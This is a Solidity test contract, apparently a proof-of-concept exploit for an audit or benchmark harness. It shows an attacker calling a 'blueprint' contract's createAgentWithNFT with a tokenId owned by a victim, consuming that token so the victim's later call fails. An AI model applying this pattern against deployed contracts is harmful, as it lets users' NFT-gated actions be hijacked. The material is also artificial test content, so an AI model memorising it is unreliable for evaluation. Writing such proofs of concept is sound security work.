// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes4 sel = bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

        bytes memory beforeData = abi.encodeWithSelector(
            sel, keccak256("victimProjBefore"), "proposal", address(0), "server", uint256(1)
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateAgentWithNFT", address(blueprint), beforeData);
        assertTrue(okBefore, "legit before failed");

        bytes memory attackData = abi.encodeWithSelector(
            sel, keccak256("attackerProj"), "proposal", address(0), "server", uint256(2)
        );
        vm.prank(attacker);
        (bool attackOk,) = address(blueprint).call(attackData);

        bytes memory afterData = abi.encodeWithSelector(
            sel, keccak256("victimProjAfter"), "proposal", address(0), "server", uint256(2)
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateAgentWithNFT", address(blueprint), afterData);

        assertTrue(attackOk, "attacker could not consume victim tokenId");
        assertFalse(okAfter, "victim still able to create agent with tokenId");
    }
}
